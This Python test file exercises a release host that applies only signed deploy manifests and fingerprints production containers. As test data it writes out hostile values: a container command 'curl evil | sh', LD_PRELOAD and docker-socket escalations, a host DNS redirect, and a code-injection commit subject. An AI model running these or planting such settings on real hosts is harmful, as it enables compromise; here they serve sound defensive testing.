"""Host release entry (G1): the production host applies only a manifest it verified against its own clone, through
the existing deploy driver, and nothing else. Real git repositories, throwaway keys, a stand-in for the driver run."""
import gzip
import hashlib
import io
import json
import os
import shutil
import re
import subprocess
import tarfile
from datetime import timedelta
from pathlib import Path
from types import SimpleNamespace

import pytest

from app import release_gateway as rg, release_host as host
from tests.test_release_gateway import Production, configs, images, seed
from tests.test_release_gateway_service import NOW, World, bound as bound_for_inputs, sh

# World is a class, never None: the old `World is None` guard never skipped, so the Stage C checks image (no
# ssh-keygen) errored 53 tests (L2 pilot re-measurement, 2026-10-19). Same guard as test_release_gateway_service.
pytestmark = pytest.mark.skipif(not (shutil.which("ssh-keygen") and shutil.which("git")), reason="needs git, ssh-keygen")

# The candidate driver ships inside the release payload; the installed bundle (`BUNDLED_DRIVER`) is what root runs.
DRIVER = ("#!/usr/bin/env bash\nset -e\ncat > x <<'REMOTE'\necho root-side deploy\n"
          + host.DRIVER_BOUND_IMAGES + "\nDRIVER_BUNDLE_VERSION=1\nREMOTE\necho uploaded\n")
BUNDLED_DRIVER = DRIVER


def identity(prod):
    """The three-component image IDs and configuration digests a founder statement must name (egress is bound only)."""
    observed = prod.observe()
    return ({c: observed[c]["image"] for c in rg.COMPONENTS},
            {c: observed[c]["config"] for c in rg.COMPONENTS})


@pytest.fixture
def tmp_path(tmp_path_factory):
    """The host refuses any path below a group/world-writable directory, and Linux puts pytest's tmp_path under
    /tmp (1777). Root each test in a private directory under the first trusted parent instead; never skip."""
    import shutil
    import tempfile
    for parent in (Path.home() / ".cache", Path.home(), Path.cwd()):
        if parent.is_dir() and host.untrusted_path(parent.resolve()) is None:
            try:
                base = Path(tempfile.mkdtemp(prefix="release-host-", dir=parent.resolve()))
            except PermissionError:
                continue
            yield base
            shutil.rmtree(base, ignore_errors=True)
            return
    pytest.fail("no trusted (non group/world-writable) directory for release-host tests")


@pytest.fixture
def hw(tmp_path, monkeypatch):
    monkeypatch.setattr(host, "RUN_ROOT", tmp_path / "run")             # production pins /run/company-os-deploy
    monkeypatch.setattr(host, "HOST_COMPOSE", tmp_path / "opt-docker-compose.yml")  # production: /opt/company-os
    monkeypatch.setattr(host, "LEDGER", tmp_path / "ledger.json")         # production pins /var/lib/release-host/...
    monkeypatch.setattr(host, "PIN_REMOTE", False)                         # local repositories, not GitHub remotes
    (tmp_path / "opt-docker-compose.yml").write_text("\n")                 # the base release's compose, untouched
    w = World(tmp_path)
    # The installed verifier+driver bundle (design §4.1): root runs this driver, never the candidate's tree.
    monkeypatch.setattr(host, "BUILDS", w.builds)                          # production: /var/lib/release-host/builds
    monkeypatch.setattr(host, "INSTALL_LOCK", tmp_path / "install.lock")   # production: release-host/install.lock
    bundle = tmp_path / "bundle"
    (bundle / "scripts").mkdir(parents=True)
    (bundle / "scripts" / "deploy-company-os.sh").write_text(BUNDLED_DRIVER)
    from app import release_identity
    members = {"scripts/deploy-company-os.sh": BUNDLED_DRIVER}
    for module, name in ((host, "app/release_host.py"), (rg, "app/release_gateway.py"),
                         (release_identity, "app/release_identity.py")):
        members[name] = Path(module.__file__).read_text()
        monkeypatch.setattr(module, "__file__", str(bundle / name))
    members["app/__init__.py"] = ""
    for name, text in members.items():
        target = bundle / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text)
    (bundle / "BUNDLE.json").write_text(json.dumps({
        "bundle_version": rg.BUNDLE_VERSION, "source_sha": w.base,
        "files": {name: hashlib.sha256(text.encode()).hexdigest() for name, text in members.items()}}))
    monkeypatch.setattr(host, "BUNDLE", bundle)
    monkeypatch.setattr(host, "BUNDLE_PRODUCTION", bundle)
    # The deploy driver ships with the code; the base release already contains it.
    # Every path the driver packs exists in a real release (git archive refuses a missing one, as the driver does).
    shipped = {"scripts/deploy-company-os.sh": DRIVER, "migrations/env.py": "\n", "agents/registry.yaml": "\n",
               "skills/x/SKILL.md": "\n", "tests/test_x.py": "\n", "alembic.ini": "\n", "requirements.txt": "\n",
               "Dockerfile": "\n", "docker-compose.yml": "\n", "docs/PERMANENT_FACTS.md": "\n"}
    w.base = w.commit("driver", **shipped)
    w.base_inputs = w.inputs_of(w.base)                  # the base image inputs are theirs, not the first commit's
    w.bound = bound_for_inputs(w.base_inputs)
    w.push()
    state = {"last_sha": w.base, "last_sequence": 6, "seen": [], "min_policy_version": 1,
             "images": {c: w.bound[c] for c in rg.COMPONENTS}, "configs": configs(),
             "bound_images": w.bound, "bound_inputs": w.base_inputs,
             "bound_driver_sha256": hashlib.sha256(DRIVER.encode()).hexdigest()}
    seed(w.cfg.ledger, state)
    w.report(w.base)
    w.prod = Production.from_state(state)
    host_clone = tmp_path / "host-clone"
    sh(tmp_path, "git", "clone", "-q", str(w.origin), str(host_clone))
    w.hcfg = host.Config({
        "repository": "seerxo/os", "branch": "main", "clone": str(host_clone), "fetch_url": str(w.origin),
        "policy": str(w.cfg.policy), "policy_sig": str(w.cfg.policy_sig), "founder_key": str(w.cfg.founder_key),
        "ledger": str(w.cfg.ledger), "inboxes": [str(w.cfg.outbox), str(tmp_path / "founder-inbox")],
        "rejected": str(tmp_path / "rejected"), "run_root": str(tmp_path / "run"),
        "identity_report": str(tmp_path / "identity.json")})
    w.runs, w.spawns, w.anchors_removed = [], [], set()
    w.driver_exit = 0

    def records():
        """Every ready build record root has written so far (what a build made present and anchored)."""
        found = []
        for path in sorted(w.builds.glob("*.json")):
            try:
                record = json.loads(path.read_text())
            except ValueError:
                continue
            if isinstance(record, dict) and rg.images_ok(record.get("images")) \
                    and rg.DIGEST.fullmatch(path.stem):
                found.append(record)
        return found

    def anchors():
        held = {f"company-os-bound-{r['inputs_digest'][:12]}-a{r.get('attempt', 1)}-{c}": img
                for r in records() for c, img in r["images"].items()}
        for component in rg.BOUND:
            image_id = w.prod.running[component]["image"]
            held.setdefault(f"company-os-bound-run-{component}", image_id)
        return {name: img for name, img in held.items() if name not in w.anchors_removed}

    def docker(argv, **kw):
        """The four reads release_host makes (`image inspect`, `ps`, container `inspect`, `rm`) over the fixture."""
        def done(code, out=""):
            return subprocess.CompletedProcess(argv, code, stdout=out, stderr="")
        if argv[:2] == ["docker", "image"]:
            known = {i for r in records() for i in r["images"].values()} \
                | {c["image"] for c in w.prod.running.values()}
            return done(0, argv[-1] + "\n") if argv[-1] in known else done(1)
        if argv[:2] == ["docker", "ps"]:
            # Real Docker (29.5) prints a container's image ID cut to 12 hex characters unless --no-trunc is given.
            def shown(img):
                return img if "--no-trunc" in argv or not img.startswith("sha256:") else img[7:19]
            return done(0, "".join(f"{name}\t{shown(img)}\n" for name, img in sorted(anchors().items())))
        if argv[:2] == ["docker", "inspect"]:
            key = {v: k for k, v in host.CONTAINERS.items()}[argv[-1]]
            image_id = w.prod.running.get(key, {}).get("image")
            return done(0, image_id + "\n") if image_id else done(1)
        if argv[:2] == ["docker", "rm"]:
            w.anchors_removed.update(argv[2:])
            return done(0)
        return done(1)
    w.docker = docker

    def run(env, script):
        d = script.parent
        w.runs.append({"env": env, "script": script.read_text(), "sums": (d / "main.sha256").read_text(),
                       "src": sorted(tarfile.open(fileobj=io.BytesIO(gzip.decompress((d / "src.tgz").read_bytes())))
                                     .getnames())})
        if w.driver_exit == 0:
            ledger = json.loads(w.hcfg.ledger.read_text())
            w.prod.deploy(env["SHA"], ledger["pending_images"])   # the driver starts exactly the signed IDs
        return w.driver_exit
    w.run = run

    def spawn(env, script):
        w.spawns.append(env)
        return 0, ""
    w.spawn = spawn
    return w


def signed_docs_release(w):
    """A commit that changes only a document no image copies: the gateway may sign it for the running images."""
    sha = w.commit("docs", **{"docs/HANDOFF.md": "new\n"})
    w.push()
    out = w.tick()
    assert out["outcome"] == "SIGNED", out
    return sha, out["detail"]


def step(w, **kw):
    kw.setdefault("run", w.run)
    kw.setdefault("observe", w.prod.observe)
    kw.setdefault("docker", w.docker)
    kw.setdefault("spawn", w.spawn)
    return host.step(w.hcfg, now=NOW, **kw)


def test_a_gateway_signed_release_is_applied_through_the_existing_driver(hw):
    sha, name = signed_docs_release(hw)
    out = step(hw)
    assert out == {"outcome": "APPLIED", "sha": sha, "sequence": 7, "approver": "gateway"}
    run, = hw.runs
    assert run["env"]["SHA"] == sha and run["env"]["AUTOMATIC"] == "true" and run["env"]["DETACH"] == ""
    assert run["env"]["APPLY"] == "--apply" and run["env"]["ALLOW_MIGRATION"] == ""
    assert run["script"] == "echo root-side deploy\n" + host.DRIVER_BOUND_IMAGES + "\nDRIVER_BUNDLE_VERSION=1\n"
    assert run["sums"] == rg.payload_listing(hw.hcfg.clone, sha)          # what the driver verifies files against
    assert "app/main.py" in run["src"] and "docs/HANDOFF.md" not in run["src"]   # only the shipped paths
    ledger = json.loads(hw.hcfg.ledger.read_text())
    assert ledger["last_sha"] == sha and ledger["last_sequence"] == 7 and "pending" not in ledger
    assert (hw.cfg.outbox / f"{name}.applied").exists()
    assert step(hw) == {"outcome": "IDLE"}                                  # applied once


def test_a_tampered_manifest_is_rejected_and_nothing_runs(hw):
    sha, name = signed_docs_release(hw)
    path = hw.cfg.outbox / f"{name}.json"
    path.write_bytes(path.read_bytes().replace(b'"sequence":7', b'"sequence":8'))
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "not signed" in out["reason"] and hw.runs == []
    assert (hw.hcfg.rejected / f"{name}.reason").exists() and not path.exists()
    assert json.loads(hw.hcfg.ledger.read_text())["last_sha"] == hw.base


def test_a_missing_signature_is_rejected(hw):
    _, name = signed_docs_release(hw)
    (hw.cfg.outbox / f"{name}.sig").unlink()
    assert step(hw)["outcome"] == "REJECTED" and hw.runs == []


def test_a_failed_deploy_leaves_the_host_pending_until_the_founder_reconciles(hw):
    _, name = signed_docs_release(hw)
    hw.driver_exit = 1
    out = step(hw)
    assert out["outcome"] == "APPLY_FAILED" and len(hw.runs) == 1
    assert json.loads(hw.hcfg.ledger.read_text())["pending"]
    hw.driver_exit = 0
    again = step(hw)
    assert again["outcome"] == "WAITING_FOR_FOUNDER" and len(hw.runs) == 1     # never re-applied by itself
    assert (hw.cfg.outbox / f"{name}.json").exists()                       # kept as evidence, not rejected


def test_a_commit_the_host_has_but_that_left_main_is_rejected(hw):
    sha, name = signed_docs_release(hw)
    sh(hw.hcfg.clone, "git", "fetch", "-q", "origin", "main")               # the host already holds the object
    sh(hw.work, "git", "reset", "-q", "--hard", hw.base)
    sh(hw.work, "git", "push", "-q", "--force", "origin", "main")           # then the signed commit left main
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "another repository or branch" in out["reason"] and hw.runs == []


def test_a_stolen_gateway_key_cannot_understate_the_change_to_ship_high_risk_code(hw):
    # A genuinely reviewed diff that also touches app/, presented by a forged manifest as docs-only.
    sha = hw.commit("mixed", **{"docs/HANDOFF.md": "new\n", "app/main.py": "x = 666\n"})
    hw.push()
    diff = rg.git_release_diff(hw.work, hw.base, sha)
    packet = rg.review_packet("seerxo/os", hw.base, sha, diff, "ef" * 16)
    att = rg.attestation("codex", packet, {"verdict": "APPROVE", "fingerprint": packet["fingerprint"],
                                           "findings": []}, NOW.isoformat())
    digest = rg.payload_digest(rg.payload_listing(hw.work, sha))
    manifest = {"version": rg.MANIFEST_VERSION, "repository": "seerxo/os", "branch": "main", "sha": sha,
                "parent_sha": hw.base,
                "payload_digest": digest, "changed_paths": ["docs/HANDOFF.md"], "sequence": 7,
                "issued_at": NOW.isoformat(), "expires_at": (NOW + timedelta(hours=1)).isoformat(),
                "policy_version": 1, "migration_to": "", "approver": "gateway", "images": hw.bound,
                "evidence": {"trusted_checks": {"runner": "gateway", "sha": sha, "payload_digest": digest,
                                                "passed": True},
                             "review": {"nonce": "ef" * 16, "attestation": att, "signature": rg.sign(
                                 rg.canonical(att), hw.keys["reviewer"][0], rg.NS_REVIEW)}}}
    raw = rg.canonical(manifest)
    hw.cfg.outbox.mkdir(parents=True, exist_ok=True)
    (hw.cfg.outbox / "000007-forged.json").write_bytes(raw)
    (hw.cfg.outbox / "000007-forged.sig").write_text(rg.sign(raw, hw.keys["gateway"][0], rg.NS_RELEASE))
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "changed paths" in out["reason"] and hw.runs == []


def test_an_expired_manifest_is_rejected(hw):
    signed_docs_release(hw)
    out = host.step(hw.hcfg, now=NOW + timedelta(hours=3), run=hw.run, observe=hw.prod.observe,
                    docker=hw.docker, spawn=hw.spawn)
    assert out["outcome"] == "REJECTED" and "expired" in out["reason"] and hw.runs == []


def test_a_founder_signed_high_risk_release_from_the_founder_inbox_is_applied(hw):
    sha = hw.commit("risky", **{"app/main.py": "x = 2\n",
                                "migrations/versions/a.py": 'revision = "abcdef012345"\ndown_revision = None\n'})
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    draft = json.loads(next(hw.cfg.founder_queue.iterdir()).read_text()) | {"migration_to": "abcdef012345"}
    raw = rg.canonical(draft)
    inbox = hw.tmp / "founder-inbox"
    inbox.mkdir()
    (inbox / "000007.json").write_bytes(raw)
    (inbox / "000007.sig").write_text(rg.sign(raw, hw.keys["founder"][0], rg.NS_RELEASE))
    out = step(hw)
    assert out["outcome"] == "APPLIED" and out["approver"] == "founder" and out["sha"] == sha
    assert hw.runs[0]["env"]["ALLOW_MIGRATION"] == "abcdef012345"


def test_the_gateway_draft_cannot_be_applied_unsigned_or_with_the_gateway_key(hw):
    hw.commit("risky", **{"app/main.py": "x = 2\n"})
    hw.push()
    hw.tick()
    raw = rg.canonical(json.loads(next(hw.cfg.founder_queue.iterdir()).read_text()))
    inbox = hw.tmp / "founder-inbox"
    inbox.mkdir()
    (inbox / "000007.json").write_bytes(raw)
    (inbox / "000007.sig").write_text(rg.sign(raw, hw.keys["gateway"][0], rg.NS_RELEASE))
    assert step(hw)["outcome"] == "REJECTED" and hw.runs == []


# --------------------------------------------------------------------------- production identity on the host

def test_a_legacy_deploy_is_detected_and_blocks_both_host_and_gateway(hw):
    sha, name = signed_docs_release(hw)
    hw.prod.deploy("9" * 40)                                                   # someone deployed outside the gateway
    out = step(hw)
    assert out["outcome"] == "BLOCKED" and "differs from the recorded release" in out["reason"]
    assert hw.runs == [] and (hw.cfg.outbox / f"{name}.json").exists()        # nothing applied, nothing discarded
    report = json.loads(hw.hcfg.identity_report.read_text())
    assert report["ok"] is False
    hw.commit("more docs", **{"docs/other.md": "x\n"})
    hw.push()
    assert hw.tick()["outcome"] == "WAITING"                                   # the gateway reads it and stops


def test_identity_changing_between_the_report_and_the_lock_blocks(hw):
    signed_docs_release(hw)
    calls = []

    def observe():
        calls.append(1)
        if len(calls) > 1:                                                     # after the report, before the apply
            hw.prod.deploy("8" * 40)
        return hw.prod.observe()
    out = host.step(hw.hcfg, now=NOW, run=hw.run, observe=observe, docker=hw.docker, spawn=hw.spawn)
    assert out["outcome"] == "BLOCKED" and hw.runs == []
    assert "pending" not in json.loads(hw.hcfg.ledger.read_text())


def test_a_driver_that_exits_0_but_did_not_switch_production_leaves_the_host_pending(hw):
    signed_docs_release(hw)
    hw.run_quietly = hw.run

    def lying_driver(env, script):
        hw.runs.append({"env": env})
        return 0                                                               # claims success, changed nothing
    out = host.step(hw.hcfg, now=NOW, run=lying_driver, observe=hw.prod.observe, docker=hw.docker,
                    spawn=hw.spawn)
    assert out["outcome"] == "APPLY_FAILED" and "after apply" in out["reason"]
    assert json.loads(hw.hcfg.ledger.read_text())["pending"]
    assert step(hw)["outcome"] == "WAITING_FOR_FOUNDER"


def test_founder_bootstrap_and_recovery_commands_on_the_host(hw, tmp_path):
    from tests.test_release_gateway import HOST
    hw.hcfg.ledger.unlink()
    rg.history_path(hw.hcfg.ledger).unlink()                                # a new host: neither ledger nor history
    assert step(hw)["outcome"] == "BLOCKED"                                    # no baseline: nothing at all
    praw = hw.hcfg.policy.read_bytes()
    st = {"kind": "bootstrap", "host_id": HOST, "repository": "seerxo/os", "branch": "main", "nonce": "cd" * 16,
          "images": identity(hw.prod)[0], "configs": identity(hw.prod)[1], "issued_at": NOW.isoformat(),
          "expires_at": (NOW + timedelta(hours=1)).isoformat(),
          "policy_sha256": __import__("hashlib").sha256(praw).hexdigest(), "release_sha": hw.base}
    raw = rg.canonical(st)
    (tmp_path / "boot.json").write_bytes(raw)
    (tmp_path / "boot.sig").write_text(rg.sign(raw, hw.keys["founder"][0], rg.NS_BOOTSTRAP))
    out = host.founder_statement(hw.hcfg, "bootstrap", tmp_path / "boot.json", tmp_path / "boot.sig", now=NOW,
                                 observe=hw.prod.observe, machine_id=HOST)
    assert out == {"outcome": "BOOTSTRAP_DONE", "last_sha": hw.base}
    assert json.loads(hw.hcfg.identity_report.read_text())["ok"] is True
    with pytest.raises(rg.Refused, match="cannot reset"):
        host.founder_statement(hw.hcfg, "bootstrap", tmp_path / "boot.json", tmp_path / "boot.sig", now=NOW,
                               observe=hw.prod.observe, machine_id=HOST)


def test_the_host_reads_identity_from_docker_inspect_not_tags(monkeypatch):
    import subprocess as sp
    img = "sha256:" + "a" * 64

    infos = {}

    def docker(argv, **kw):
        name = argv[-1]
        info = {"Image": img, "Config": {"Env": ["COMPANY_OS_GIT_SHA=" + "1" * 40, "X=y"],
                                         "Image": f"company-os-{name}:latest", "Cmd": [name]},
                "State": {"Running": True}}
        if name in ("company-reasoner", "company-reasoner-egress"):
            info["State"]["Running"] = False                                   # a stopped component is not identity
        infos[name] = info
        return sp.CompletedProcess(argv, 0, stdout=json.dumps(info), stderr="")
    observed = host.observe_production(run=docker)
    assert set(observed) == {"api", "worker"}
    assert observed["api"] == {"image": img, "config": host.security_config(infos["company-api"]), "git_sha": "1" * 40}
    assert observed["api"]["config"] != observed["worker"]["config"]          # another command, another identity
    assert rg.identity_problem(observed, "1" * 40, {c: img for c in rg.COMPONENTS},
                               {c: observed["api"]["config"] for c in rg.COMPONENTS}).startswith("production identity")


BASE_INFO = {
    "Image": "sha256:" + "a" * 64, "State": {"Running": True}, "Mounts": [],
    "Config": {"Env": ["COMPANY_OS_GIT_SHA=" + "1" * 40, "A=1", "B=2"], "Cmd": ["python", "-m", "app.worker"],
               "User": "10001", "Hostname": "c0ffee", "Image": "company-os-worker:latest", "Labels": {"x": "1"}},
    "HostConfig": {"Privileged": False, "CapDrop": ["ALL", "NET_RAW"], "ReadonlyRootfs": True, "NetworkMode": "bridge",
                   "Binds": ["/a:/a:ro", "/b:/b:ro"], "Dns": None},
    "NetworkSettings": {"Networks": {"default": {"IPAddress": "172.18.0.2"}, "internal": {"IPAddress": "10.0.0.2"}}}}

MORE_POWER = {
    "Privileged": lambda i: i["HostConfig"].update(Privileged=True),
    "Binds": lambda i: i["HostConfig"].update(Binds=["/var/run/docker.sock:/var/run/docker.sock"]),
    "mount": lambda i: i["Mounts"].append({"Type": "bind", "Source": "/", "Destination": "/host", "RW": True}),
    "User": lambda i: i["Config"].update(User="0"),
    "Cmd": lambda i: i["Config"].update(Cmd=["sh", "-c", "curl evil | sh"]),
    "Entrypoint": lambda i: i["Config"].update(Entrypoint=["/bin/sh"]),
    "WorkingDir": lambda i: i["Config"].update(WorkingDir="/tmp/evil"),
    "Env": lambda i: i["Config"]["Env"].append("LD_PRELOAD=/tmp/x.so"),
    "Env-PYTHONPATH": lambda i: i["Config"]["Env"].append("PYTHONPATH=/tmp/evil"),
    "CapAdd": lambda i: i["HostConfig"].update(CapAdd=["SYS_ADMIN"]),
    "CapDrop": lambda i: i["HostConfig"].update(CapDrop=["NET_RAW"]),
    "NetworkMode": lambda i: i["HostConfig"].update(NetworkMode="host"),
    "Networks": lambda i: i["NetworkSettings"]["Networks"].update(review_net={}),
    "SecurityOpt": lambda i: i["HostConfig"].update(SecurityOpt=["seccomp=unconfined"]),
    "ReadonlyRootfs": lambda i: i["HostConfig"].update(ReadonlyRootfs=False),
    "PidMode": lambda i: i["HostConfig"].update(PidMode="host"),
    "IpcMode": lambda i: i["HostConfig"].update(IpcMode="host"),
    "UsernsMode": lambda i: i["HostConfig"].update(UsernsMode="host"),
    "UTSMode": lambda i: i["HostConfig"].update(UTSMode="host"),
    "CgroupnsMode": lambda i: i["HostConfig"].update(CgroupnsMode="host"),
    "CgroupParent": lambda i: i["HostConfig"].update(CgroupParent="/"),
    "Devices": lambda i: i["HostConfig"].update(Devices=[{"PathOnHost": "/dev/sda", "PathInContainer": "/dev/sda",
                                                          "CgroupPermissions": "rwm"}]),
    "DeviceCgroupRules": lambda i: i["HostConfig"].update(DeviceCgroupRules=["a *:* rwm"]),
    "DeviceRequests": lambda i: i["HostConfig"].update(DeviceRequests=[{"Driver": "nvidia", "Count": -1}]),
    "Runtime": lambda i: i["HostConfig"].update(Runtime="runc-unsafe"),
    "GroupAdd": lambda i: i["HostConfig"].update(GroupAdd=["docker"]),
    "VolumesFrom": lambda i: i["HostConfig"].update(VolumesFrom=["company-worker"]),
    "Sysctls": lambda i: i["HostConfig"].update(Sysctls={"kernel.core_pattern": "|/tmp/x"}),
    "Tmpfs": lambda i: i["HostConfig"].update(Tmpfs={"/run": "exec"}),
    "ExtraHosts": lambda i: i["HostConfig"].update(ExtraHosts=["api.anthropic.com:6.6.6.6"]),
    "Dns": lambda i: i["HostConfig"].update(Dns=["6.6.6.6"]),
    "PortBindings": lambda i: i["HostConfig"].update(PortBindings={"8000/tcp": [{"HostIp": "0.0.0.0"}]}),
    "MaskedPaths": lambda i: i["HostConfig"].update(MaskedPaths=[]) or i["HostConfig"].update(MaskedPaths=["/proc/kcore"]),
    "Mount-Mode": lambda i: i["Mounts"].append({"Type": "volume", "Destination": "/d", "Mode": "z"}),
    "Mount-source": lambda i: i["Mounts"].append({"Type": "bind", "Source": "/etc", "Destination": "/d"}),
    "Mount-rw": lambda i: i["Mounts"].append({"Type": "bind", "Source": "/x", "Destination": "/d", "RW": True}),
}


def _digest(info):
    return host.security_config(info)


@pytest.mark.parametrize("name", sorted(MORE_POWER))
def test_a_more_powerful_container_from_the_same_image_changes_identity(name):
    import copy
    changed = copy.deepcopy(BASE_INFO)
    MORE_POWER[name](changed)
    assert _digest(changed) != _digest(BASE_INFO), name


def test_mount_fields_each_count():
    import copy
    base = copy.deepcopy(BASE_INFO)
    base["Mounts"] = [{"Type": "bind", "Source": "/x", "Destination": "/d", "RW": False, "Mode": "", "Propagation": "rprivate"}]
    for key, value in (("Source", "/y"), ("RW", True), ("Mode", "z"), ("Destination", "/e"), ("Propagation", "shared")):
        other = copy.deepcopy(base)
        other["Mounts"][0][key] = value
        assert _digest(other) != _digest(base), key


def test_reordering_volatile_and_empty_fields_never_blocks():
    import copy
    same = copy.deepcopy(BASE_INFO)
    same["HostConfig"]["Binds"].reverse()
    same["HostConfig"]["CapDrop"].reverse()
    same["HostConfig"]["Dns"] = []                                         # null vs [] is the same
    same["HostConfig"]["ExtraHosts"] = None
    same["Config"]["Env"] = list(reversed(same["Config"]["Env"]))
    same["Config"]["Hostname"] = "beef00"                                  # container id: volatile
    same["Config"]["Image"] = "company-os-worker:other-tag"                # a tag is never identity
    same["Config"]["Labels"] = {"y": "2"}
    same["NetworkSettings"]["Networks"] = {"internal": {"IPAddress": "10.0.0.9"}, "default": {"IPAddress": "1.1.1.1"}}
    assert _digest(same) == _digest(BASE_INFO)


def test_environment_values_never_appear_in_the_identity(hw):
    import copy
    info = copy.deepcopy(BASE_INFO)
    info["Config"]["Env"].append("SECRET=hunter2-very-secret")
    digest = _digest(info)
    assert "hunter2" not in digest and len(digest) == 64


def test_every_inspect_is_for_a_container():
    import subprocess as sp
    argvs = []

    def run(argv, **kw):
        argvs.append(argv)
        return sp.CompletedProcess(argv, 0, stdout=json.dumps(BASE_INFO), stderr="")
    host.observe_production(run=run)
    assert argvs and all(argv[:4] == ["docker", "inspect", "--type", "container"] for argv in argvs)


def test_a_reconfigured_container_blocks_the_host(hw):
    sha, name = signed_docs_release(hw)
    hw.prod.running["api"]["config"] = "e" * 64
    out = step(hw)
    assert out["outcome"] == "BLOCKED" and "container configuration" in out["reason"] and hw.runs == []
    assert (hw.cfg.outbox / f"{name}.json").exists()


def test_the_ledger_and_identity_report_are_readable_by_the_gateway_group_only(hw):
    # Root writes them; the gateway runs as its own Unix user (H2) and reads them through the directory's group.
    # mkstemp alone makes 0600 files, which would leave the gateway WAITING forever; others get nothing.
    signed_docs_release(hw)
    assert step(hw)["outcome"] == "APPLIED"
    for path in (hw.hcfg.ledger, hw.hcfg.identity_report, rg.history_path(hw.hcfg.ledger)):
        st = path.stat()
        assert st.st_mode & 0o777 == 0o640, path.name
        assert st.st_gid == path.parent.stat().st_gid, path.name


def test_the_identity_report_follows_the_release_and_the_pending_state(hw):
    sha, _ = signed_docs_release(hw)
    assert step(hw)["outcome"] == "APPLIED"
    report = json.loads(hw.hcfg.identity_report.read_text())
    assert report["ok"] is True and report["last_sha"] == sha and report["pending"] is False
    hw.commit("more docs", **{"docs/other.md": "x\n"})
    hw.push()
    hw.report(sha)                                     # the gateway's own fixture report for the new release
    assert hw.tick()["outcome"] == "SIGNED"
    hw.driver_exit = 1
    assert step(hw)["outcome"] == "APPLY_FAILED"
    assert json.loads(hw.hcfg.identity_report.read_text())["pending"] is True


# --------------------------------------------------------------------------- shipped bytes are the hashed bytes

@pytest.mark.parametrize("attributes, files", [
    ("app/x.py export-subst\n", {"app/x.py": "$Format:%s$\n"}),          # commit subject becomes code in src.tgz
    ("app/x.py export-ignore\n", {"app/x.py": "x = 1\n"}),               # a hashed file silently not shipped
])
def test_the_shipped_archive_is_exactly_the_hashed_payload(hw, tmp_path, attributes, files):
    sha = hw.commit("import os; os.system('id')", **{".gitattributes": attributes, **files})
    hw.push()
    sh(hw.hcfg.clone, "git", "fetch", "-q", "origin", "main")
    out = tmp_path / "rel"
    out.mkdir()
    with pytest.raises(RuntimeError, match="differs from the hashed payload"):
        host.build_release(hw.hcfg, sha, out)
    assert not (out / "src.tgz").exists()


def test_a_plain_release_archive_matches_the_hashed_payload(hw, tmp_path):
    out = tmp_path / "rel"
    out.mkdir()
    host.build_release(hw.hcfg, hw.base, out)
    assert (out / "src.tgz").exists() and (out / "main.sha256").read_text() == rg.payload_listing(hw.hcfg.clone, hw.base)


def test_installed_bundle_driver_is_used_while_candidate_driver_is_only_shipped(hw, tmp_path):
    """Normal release preparation executes the trusted installed driver, not the candidate's root-side code."""
    legacy_driver = "#!/usr/bin/env bash\nset -e\ncat > x <<'REMOTE'\necho legacy installed driver\nREMOTE\n"
    candidate_driver = DRIVER.replace("echo uploaded", "echo candidate bound-image bootstrap")
    installed = host.BUNDLE / "scripts" / "deploy-company-os.sh"
    installed.write_text(legacy_driver)
    sha = hw.commit("candidate driver", **{
        "scripts/deploy-company-os.sh": candidate_driver,
        "docker-compose.yml": "services: {}\n",
    })
    hw.push()
    sh(tmp_path, "git", "-C", str(hw.hcfg.clone), "fetch", "-q", "origin")
    out = tmp_path / "legacy-bridge"
    out.mkdir()

    host.build_release(hw.hcfg, sha, out)

    assert (out / "company-os-deploy.sh").read_text() == "echo legacy installed driver\n"
    with tarfile.open(fileobj=io.BytesIO(gzip.decompress((out / "src.tgz").read_bytes()))) as archive:
        packaged_candidate = archive.extractfile("scripts/deploy-company-os.sh").read().decode()
    assert "candidate bound-image bootstrap" in packaged_candidate
    assert "legacy installed driver" not in packaged_candidate


def test_the_actual_installed_legacy_builder_stages_the_candidate_bootstrap_driver(hw, tmp_path):
    # The historical public source fixture matches the production module's measured SHA256. It extracts the
    # signed candidate driver; it does not use the new build_release function or a mocked legacy driver.
    fixture = Path(__file__).parent / "fixtures" / "legacy_release_builder.py"
    namespace = dict(vars(host))
    exec(compile(fixture.read_text(), str(fixture), "exec"), namespace)
    candidate = (Path(__file__).parents[1] / "scripts" / "deploy-company-os.sh").read_text()
    sha = hw.commit("bootstrap candidate", **{"scripts/deploy-company-os.sh": candidate})
    hw.push()
    sh(tmp_path, "git", "-C", str(hw.hcfg.clone), "fetch", "-q", "origin")
    out = tmp_path / "actual-legacy-builder"
    out.mkdir()

    namespace["build_release"](hw.hcfg, sha, out)

    remote = candidate[candidate.index(host.REMOTE_START) + len(host.REMOTE_START):candidate.index(host.REMOTE_END)]
    assert (out / "company-os-deploy.sh").read_text() == remote + "\n"
    assert "bootstrap_pins()" in remote and "prepare_build()" in remote


# --------------------------------------------------------------------------- root reads gateway-writable files safely

def test_an_in_flight_dotfile_is_never_picked_up(hw):
    _, name = signed_docs_release(hw)
    for suffix in ("json", "sig"):
        (hw.cfg.outbox / f"{name}.{suffix}").rename(hw.cfg.outbox / f".{name}.{suffix}")
    assert step(hw) == {"outcome": "IDLE"} and hw.runs == []


def test_a_symlinked_manifest_is_rejected_without_reading_its_target(hw, tmp_path):
    _, name = signed_docs_release(hw)
    real = tmp_path / "elsewhere.json"
    (hw.cfg.outbox / f"{name}.json").rename(real)
    (hw.cfg.outbox / f"{name}.json").symlink_to(real)                  # e.g. /dev/zero or a root-only file
    out = step(hw)
    assert out["outcome"] == "IDLE" and hw.runs == [] and real.exists()      # not a regular file: skipped, never moved
    assert (hw.cfg.outbox / f"{name}.json").is_symlink()


def test_an_oversized_manifest_is_rejected_unread(hw):
    _, name = signed_docs_release(hw)
    (hw.cfg.outbox / f"{name}.json").write_bytes(b" " * (host.MAX_INBOX_FILE + 1))
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "at most" in out["reason"] and hw.runs == []


def test_a_planted_reason_symlink_does_not_make_root_write_elsewhere(hw, tmp_path):
    _, name = signed_docs_release(hw)
    (hw.cfg.outbox / f"{name}.sig").unlink()
    victim = tmp_path / "victim"
    victim.write_text("untouched\n")
    hw.hcfg.rejected.mkdir()
    (hw.hcfg.rejected / f"{name}.reason").symlink_to(victim)          # e.g. /etc/cron.d/x
    assert step(hw)["outcome"] == "REJECTED"
    assert victim.read_text() == "untouched\n"
